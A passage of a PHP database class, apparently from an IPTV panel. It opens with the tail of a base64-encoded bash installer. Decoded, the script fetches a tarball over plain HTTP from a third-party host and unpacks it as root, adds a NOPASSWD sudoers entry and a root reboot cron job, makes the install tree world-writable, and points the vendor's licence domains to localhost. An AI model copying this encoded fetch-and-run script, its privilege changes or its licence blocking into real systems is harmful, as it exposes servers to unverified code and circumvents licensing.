GxpYnBuZzEyLTAgPiAvZGV2L251bGwKCWVsc2UKCQl3Z2V0IC1xIC1PIC90bXAvbGlicG5nMTIuZGViIGh0dHA6Ly9taXJyb3JzLmtlcm5lbC5vcmcvdWJ1bnR1L3Bvb2wvbWFpbi9saWJwL2xpYnBuZy9saWJwbmcxMi0wXzEuMi41NC0xdWJ1bnR1MV9hbWQ2NC5kZWIKCQlkcGtnIC1pIC90bXAvbGlicG5nMTIuZGViID4gL2Rldi9udWxsCgkJYXB0LWdldCBpbnN0YWxsIC15ID4gL2Rldi9udWxsCgkJcm0gLWYgL3RtcC9saWJwbmcxMi5kZWIKCWZpCgoJYWRkdXNlciAtLXN5c3RlbSAtLXNoZWxsIC9iaW4vZmFsc2UgLS1ncm91cCAtLWRpc2FibGVkLWxvZ2luIHh0cmVhbWNvZGVzID4gL2Rldi9udWxsCglta2RpciAvaG9tZS94dHJlYW1jb2RlcwoJZWNobyAiNTAiID4gL3RtcC9pbnRyby5wcm9nCn0KCmNvbmZpZ3VyZSgpIHsKICAKCglpZiBncmVwICJ4dHJlYW1jb2RlcyIgL2V0Yy9mc3RhYiA+IC9kZXYvbnVsbAoJCXRoZW4KCQkJZWNobyAidG1wZnMgaXMgdGhlcmUuLi4iOwoJCWVsc2UKCQkJc3VkbyBlY2hvICJ0bXBmcyAvaG9tZS94dHJlYW1jb2Rlcy9pcHR2X3h0cmVhbV9jb2Rlcy9zdHJlYW1zIHRtcGZzIGRlZmF1bHRzLG5vYXRpbWUsbm9zdWlkLG5vZGV2LG5vZXhlYyxtb2RlPTE3Nzcsc2l6ZT05MCUgMCAwIiA+PiAvZXRjL2ZzdGFiCgkJCXN1ZG8gZWNobyAidG1wZnMgL2hvbWUveHRyZWFtY29kZXMvaXB0dl94dHJlYW1fY29kZXMvdG1wIHRtcGZzIGRlZmF1bHRzLG5vYXRpbWUsbm9zdWlkLG5vZGV2LG5vZXhlYyxtb2RlPTE3Nzcsc2l6ZT0yRyAwIDAiID4+IC9ldGMvZnN0YWIKCQkJc3VkbyBtb3VudCAtYXYgID4gL2Rldi9udWxsCglmaQoJCglpZiBncmVwICJ4dHJlYW1jb2RlcyIgL2V0Yy9zdWRvZXJzID4gL2Rldi9udWxsCgkJdGhlbgoJCQllY2hvICJzdWRvZXJzIHRoZXJlLi4uIjsKCQllbHNlCgkJCXN1ZG8gZWNobyAieHRyZWFtY29kZXMgQUxMID0gKHJvb3QpIE5PUEFTU1dEOiAvc2Jpbi9pcHRhYmxlcyIgPj4gL2V0Yy9zdWRvZXJzCglmaQoJCglpZiBbIC1mICIvZXRjL2luaXQuZC94dHJlYW1jb2RlcyIgXTsKCQl0aGVuCgkJICAgZWNobyAiRmlsZSAvZXRjL2luaXQuZC94dHJlYW1jb2RlcyBleGlzdC4iCgkJZWxzZQoJCSAgIHN1ZG8gZWNobyAiIyEgL2Jpbi9iYXNoIiA+IC9ldGMvaW5pdC5kL3h0cmVhbWNvZGVzCgkJICAgc3VkbyBlY2hvICIvaG9tZS94dHJlYW1jb2Rlcy9pcHR2X3h0cmVhbV9jb2Rlcy9zdGFydF9zZXJ2aWNlcy5zaCIgPj4gL2V0Yy9pbml0LmQveHRyZWFtY29kZXMKCQkgICBzdWRvIGNobW9kICt4IC9ldGMvaW5pdC5kL3h0cmVhbWNvZGVzID4gL2Rldi9udWxsCglmaQoJCglpZiBncmVwICJyZWJvb3Qgcm9vdCAvaG9tZS94dHJlYW1jb2Rlcy9pcHR2X3h0cmVhbV9jb2RlcyIgL2V0Yy9jcm9udGFiID4gL2Rldi9udWxsCgkJdGhlbgoJCQllY2hvICJjcm9udGFiIGlzIHRoZXJlLi4uIjsKCQllbHNlCgkJCXN1ZG8gZWNobyAiQHJlYm9vdCByb290IC9ob21lL3h0cmVhbWNvZGVzL2lwdHZfeHRyZWFtX2NvZGVzL3N0YXJ0X3NlcnZpY2VzLnNoIiA+PiAvZXRjL2Nyb250YWIKCWZpCgkKCXN1ZG8gcm0gLWYgL3Vzci9iaW4vZmZtcGVnCgkKCXN1ZG8gbG4gLXMgL2hvbWUveHRyZWFtY29kZXMvaXB0dl94dHJlYW1fY29kZXMvYmluL2ZmbXBlZyAvdXNyL2Jpbi8KCXN1ZG8gY2hvd24geHRyZWFtY29kZXM6eHRyZWFtY29kZXMgLVIgL2hvbWUveHRyZWFtY29kZXMgPiAvZGV2L251bGwKCXN1ZG8gY2htb2QgLVIgMDc3NyAvaG9tZS94dHJlYW1jb2RlcyA+IC9kZXYvbnVsbAogICAgc3VkbyBjaG1vZCAreCAvaG9tZS94dHJlYW1jb2Rlcy9pcHR2X3h0cmVhbV9jb2Rlcy9zdGFydF9zZXJ2aWNlcy5zaCA+IC9kZXYvbnVsbAoJCgllY2hvICI2MCIgPiAvdG1wL2ludHJvLnByb2cKCQoJaWYgZ3JlcCAieHRyZWFtLWNvZGVzLmNvbSIgL2V0Yy9ob3N0cyA+IC9kZXYvbnVsbAoJCXRoZW4KCQkJZWNobyAiaG9zdHMgdGhlcmUuLi4iOwoJCWVsc2UKCQkJc3VkbyBlY2hvICIxMjcuMC4wLjEgICAgYXBpLnh0cmVhbS1jb2Rlcy5jb20iID4+IC9ldGMvaG9zdHMKCQkJc3VkbyBlY2hvICIxMjcuMC4wLjEgICAgeHRyZWFtLWNvZGVzLmNvbSIgPj4gL2V0Yy9ob3N0cwoJCQlzdWRvIGVjaG8gIjEyNy4wLjAuMSAgICBkb3dubG9hZHMueHRyZWFtLWNvZGVzLmNvbSIgPj4gL2V0Yy9ob3N0cwoJZmkKCQoJZWNobyAiNzAiID4gL3RtcC9pbnRyby5wcm9nCgkKfQoKZG93bmxvYWQoKSB7CgkKCXdnZXQgLXEgLU8gIi90bXAvbmFuby50YXIuZ3oiIGh0dHA6Ly9pbnRyby5wcy91cGxvYWRzL2lwdHYveGNfTEIudGFyLmd6CiAgICAjaWYgb3MucGF0aC5leGlzdHMoIi90bXAveHRyZWFtY29kZXMudGFyLmd6Iik6CgkKICAgIHN1ZG8gdGFyIC16eHZmICIvdG1wL25hbm8udGFyLmd6IiAtQyAiL2hvbWUveHRyZWFtY29kZXMvIiA+IC9kZXYvbnVsbAogICAgcm0gLWYgL3RtcC9uYW5vLnRhci5negoJCgllY2hvICI5MCIgPiAvdG1wL2ludHJvLnByb2cKCn0Kc3RhcnRTZXJ2aWNlKCkgewogIAogIGVjaG8gIjk1IiA+IC90bXAvaW50cm8ucHJvZwogIAogIHN1ZG8gY3AgLXIgL3RtcC9jb25maWcgL2hvbWUveHRyZWFtY29kZXMvaXB0dl94dHJlYW1fY29kZXMvY29uZmlnCiAgc3VkbyBybSAtZiAvdG1wL2NvbmZpZwogIAogIHN1ZG8gc2VkIC1pICcwLC9saXN0ZW4gWzAtOV0qOy9zLy9saXN0ZW4ge2h0dHBfYnJvYWRjYXN0X3BvcnR9Oy8nIC9ob21lL3h0cmVhbWNvZGVzL2lwdHZfeHRyZWFtX2NvZGVzL25naW54L2NvbmYvbmdpbnguY29uZgogIAogIAogIHJtIC1mIC9ob21lL3h0cmVhbWNvZGVzL2lwdHZfeHRyZWFtX2NvZGVzL3BocC8qLnBpZAogIAogIC9ob21lL3h0cmVhbWNvZGVzL2lwdHZfeHRyZWFtX2NvZGVzL3N0YXJ0X3NlcnZpY2VzLnNoCiAgCiAgZWNobyAid3d3LmludHJvLnBzIiA+IC9ob21lL3h0cmVhbWNvZGVzL2lwdHZfeHRyZWFtX2NvZGVzL3d3d2Rpci9pbmRleC5waHA7CiAgCiAgZWNobyAiMTAwIiA+IC90bXAvaW50cm8ucHJvZwogIAp9CgplY2hvICJJbnN0YWxsaW5nIHBhY2thZ2VzIjsKc2xlZXAgMTsKSW5zdGFsbFBhY2thZ2VzOwoKZWNobyAiZG93bmxvYWQgLi4uLi4uLi4iOwpzbGVlcCAxOwpkb3dubG9hZAoKZWNobyAiY29uZmlndXJlIC4uLi4uLi4uIjsKc2xlZXAgMTsKY29uZmlndXJlOwoKZWNobyAiU3RhcnRpbmcgWHRyZWFtIENvZGVzLi4uIjsKc2xlZXAgMTsKc3RhcnRTZXJ2aWNlOwoKCg==';
    }
    private function _escape($entries)
    {
        $entries = (array)$entries;
        $result = [];
        foreach( $entries as $entry ) 
        {
            $entry = explode('.', $entry);
            $entry = array_map(function($value)
            {
                $value = trim(trim($value, '`'));
                if( $value !== '*' && !$this->_is_mysql_function($value) ) 
                {
                    return '`' . $value . '`';
                }
                return $value;
            }, $entry);
            $result[] = implode('.', $entry);
        }
        return implode(', ', $result);
    }
    private function _fix_pow($value)
    {
        $value = (string)$value;
        if( preg_match('/E\-([0-9]+)$/', $value, $matches) > 0 ) 
        {
            $value = '0.' . str_repeat('0', $matches[1] - 1) . preg_replace('/\./', '', substr($value, 0, -1 * strlen($matches[0])));
        }
        return number_format($value, 3);
    }
    private function _is_mysql_function($value)
    {
        $valid = false;
        if( !is_array($value) && preg_match('/[a-z\_]+\(/i', $value) && preg_match_all('/([a-z\_]+\()/i', $value, $matches) ) 
        {
            $valid = true;
            foreach( $matches[0] as $match ) 
            {
                if( !in_array(strtoupper(substr($match, 0, -1)), $this->mysql_functions) ) 
                {
                    $valid = false;
                    break;
                }
            }
        }
        return $valid;
    }
    private function _is_result($value)
    {
        return $value instanceof mysqli_result;
    }
    private function _log($category, $data, $fatal = true)
    {
        if( $this->debug !== false ) 
        {
            if( $category != 'warnings' && $this->debug_show_backtrace ) 
            {
                $backtrace_data = debug_backtrace();
                unset($backtrace_data[0]);
                $data['backtrace'] = [];
                foreach( $backtrace_data as $backtrace ) 
                {
                    $data['backtrace'][] = [
                        $this->language['file'] => (isset($backtrace['file']) ? $backtrace['file'] : ''), 
                        $this->language['function'] => $backtrace['function'] . '()', 
                        $this->language['line'] => (isset($backtrace['line']) ? $backtrace['line'] : '')
                    ];
                }
            }
            $this->debug_info[$category][] = $data;
            if( $fatal && $this->halt_on_errors ) 
            {
                exit();
            }
            return false;
        }
        else if( ($category == 'unsuccessful-queries' || $category == 'errors') && $this->debug === false ) 
        {
            $backtraceInfo = debug_backtrace();
            error_log('Zebra_Database (MySQL): ' . ((isset($data['error']) ? $data['error'] : $data['message'])) . print_r(' in ' . $backtraceInfo[1]['file'] . ' on line ' . $backtraceInfo[1]['line'], true));
        }
    }
    private function _manage_unbuffered_query_info(&$resource, &$result)
    {
        if( !$result ) 
        {
            $this->found_rows = $this->returned_rows = $resource->num_rows;
            if( $this->debug === true ) 
            {
                $this->debug_info['successful-queries'][$resource->log_index]['returned_rows'] = $resource->num_rows;
                if( isset($resource->calc_rows) && $resource->calc_rows ) 
                {
                    $found_rows = mysqli_fetch_assoc(mysqli_query($this->connection, 'SELECT FOUND_ROWS()'));
                    $this->found_rows = $found_rows['FOUND_ROWS()'];
                }
                if( isset($resource->explain) && $resource->explain ) 
                {
                    $explain_resource = mysqli_query($this->connection, 'EXPLAIN EXTENDED ' . $resource->query);
                    while( $row = mysqli_fetch_assoc($explain_resource) ) 
                    {
                        $this->debug_info['successful-queries'][$resource->log_index]['explain'][] = $row;
                    }
                }
            }
        }
        else if( $this->debug === true && count($this->debug_info['successful-queries'][$resource->log_index]['records']) < $this->debug_show_records ) 
        {
            $this->debug_info['successful-queries'][$resource->log_index]['records'][] = $result;
        }
    }
    private function _write_log($daily = false, $hourly = false, $backtrace = false)
    {
        $file_name = 'log';
        if( $hourly ) 
        {
            $daily = true;
        }
        $file_name .= ($daily ? '-' . @date('Ymd') : '');
        $file_name .= ($hourly ? '-' . @date('H') : '');
        $file_name .= '.txt';
        if( $handle = @fopen(@rtrim($this->log_path, '/') . '/' . $file_name, 'a+') ) 
        {
            if( isset($this->debug_info['successful-queries']) ) 
            {
                foreach( $this->debug_info['successful-queries'] as $debug_info ) 
                {
                    $pattern = [
                        "/\\s*(.*)\n|\r/", 
                        "/\n|\r/"
                    ];
                    $replace = [
                        ' $1', 
                        ' '
                    ];
                    $labels = [
                        strtoupper($this->language['date']), 
                        strtoupper('query'), 
                        strtoupper($this->language['execution_time']), 
                        strtoupper($this->language['warning']), 
                        strtoupper($this->language['error']), 
                        strtoupper($this->language['from_cache']), 
                        strtoupper($this->language['yes']), 
                        strtoupper($this->language['no']), 
                        strtoupper($this->language['backtrace']), 
                        strtoupper($this->language['file']), 
                        strtoupper($this->language['line']), 
                        strtoupper($this->language['function']), 
                        strtoupper($this->language['unbuffered'])
                    ];
                    $longest_label_length = 0;
                    foreach( $labels as $label ) 
                    {
                        if( $longest_label_length < strlen($label) ) 
                        {
                            $longest_label_length = strlen(utf8_decode($label));
                        }
                    }
                    fwrite($handle, print_r(str_pad('', $longest_label_length + 4, '#', STR_PAD_RIGHT) . "\n" . '# ' . $labels[0] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[0])), ' ', STR_PAD_RIGHT) . '#: ' . @date('Y M d H:i:s') . "\n" . '# ' . $labels[1] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[1])), ' ', STR_PAD_RIGHT) . '#: ' . trim(preg_replace($pattern, $replace, $debug_info['query'])) . "\n" . ((isset($debug_info['execution_time']) ? '# ' . $labels[2] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[2])), ' ', STR_PAD_RIGHT) . '#: ' . $this->_fix_pow($debug_info['execution_time']) . ' ' . $this->language['seconds'] . "\n" : '')) . ((isset($debug_info['warning']) && $debug_info['warning'] != '' ? '# ' . $labels[3] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[3])), ' ', STR_PAD_RIGHT) . '#: ' . strip_tags($debug_info['warning']) . "\n" : '')) . ((isset($debug_info['error']) && $debug_info['error'] != '' ? '# ' . $labels[4] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[4])), ' ', STR_PAD_RIGHT) . '#: ' . $debug_info['error'] . "\n" : '')) . (($debug_info['affected_rows'] === false && isset($debug_info['from_cache']) && $debug_info['from_cache'] != 'nocache' ? '# ' . $labels[5] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[5])), ' ', STR_PAD_RIGHT) . '#: ' . $labels[6] . "\n" : '')) . ((isset($debug_info['unbuffered']) && $debug_info['unbuffered'] ? '# ' . $labels[12] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[12])), ' ', STR_PAD_RIGHT) . '#: ' . $labels[6] . "\n" : '')), true));
                    if( $backtrace ) 
                    {
                        fwrite($handle, print_r('# ' . str_pad('', $longest_label_length + 1, ' ', STR_PAD_RIGHT) . '#' . "\n" . '# ' . $labels[8] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[8])), ' ', STR_PAD_RIGHT) . '#:' . "\n", true));
                        foreach( $debug_info['backtrace'] as $backtrace ) 
                        {
                            fwrite($handle, print_r('# ' . str_pad('', $longest_label_length + 1, ' ', STR_PAD_RIGHT) . '#' . "\n" . '# ' . $labels[9] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[9])), ' ', STR_PAD_RIGHT) . '#: ' . $backtrace[$this->language['file']] . "\n" . '# ' . $labels[10] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[10])), ' ', STR_PAD_RIGHT) . '#: ' . $backtrace[$this->language['line']] . "\n" . '# ' . $labels[11] . ':' . str_pad('', $longest_label_length - strlen(utf8_decode($labels[11])), ' ', STR_PAD_RIGHT) . '#: ' . $backtrace[$this->language['function']] . "\n", true));
                        }
                    }
                    fwrite($handle, str_pad('', $longest_label_length + 4, '#', STR_PAD_RIGHT) . "\n\n");
                }
            }
            fclose($handle);
        }
        else
        {
            trigger_error($this->language['could_not_write_to_log'], 256);
        }
    }
    public function __destruct()
    {
        $this->free_result();
    }
    public function query_fast($sql)
    {
        $start = microtime(true);
        $res = mysqli_query($this->connection, $sql);
        if( $this->connection->error != '' ) 
        {
            $backtraceInfo = debug_backtrace();
            echo 'Error connecting to server ... <!--' . $this->connection->error . '-->';
            $this->_log('unsuccessful-queries', [
                'query' => $sql, 
                'error' => mysqli_error($this->connection)
            ]);
        }
        $this->returned_rows = $this->num_rows = $this->found_rows = @mysqli_num_rows($res);
        $this->affected_rows = @mysqli_affected_rows($this->connection);
        if( class_exists('PanelLogger') ) 
        {
            PanelLogger::query($sql, intval((microtime(true) - $start) * 1000), $this->connection->error);
        }
        return $res;
    }
}
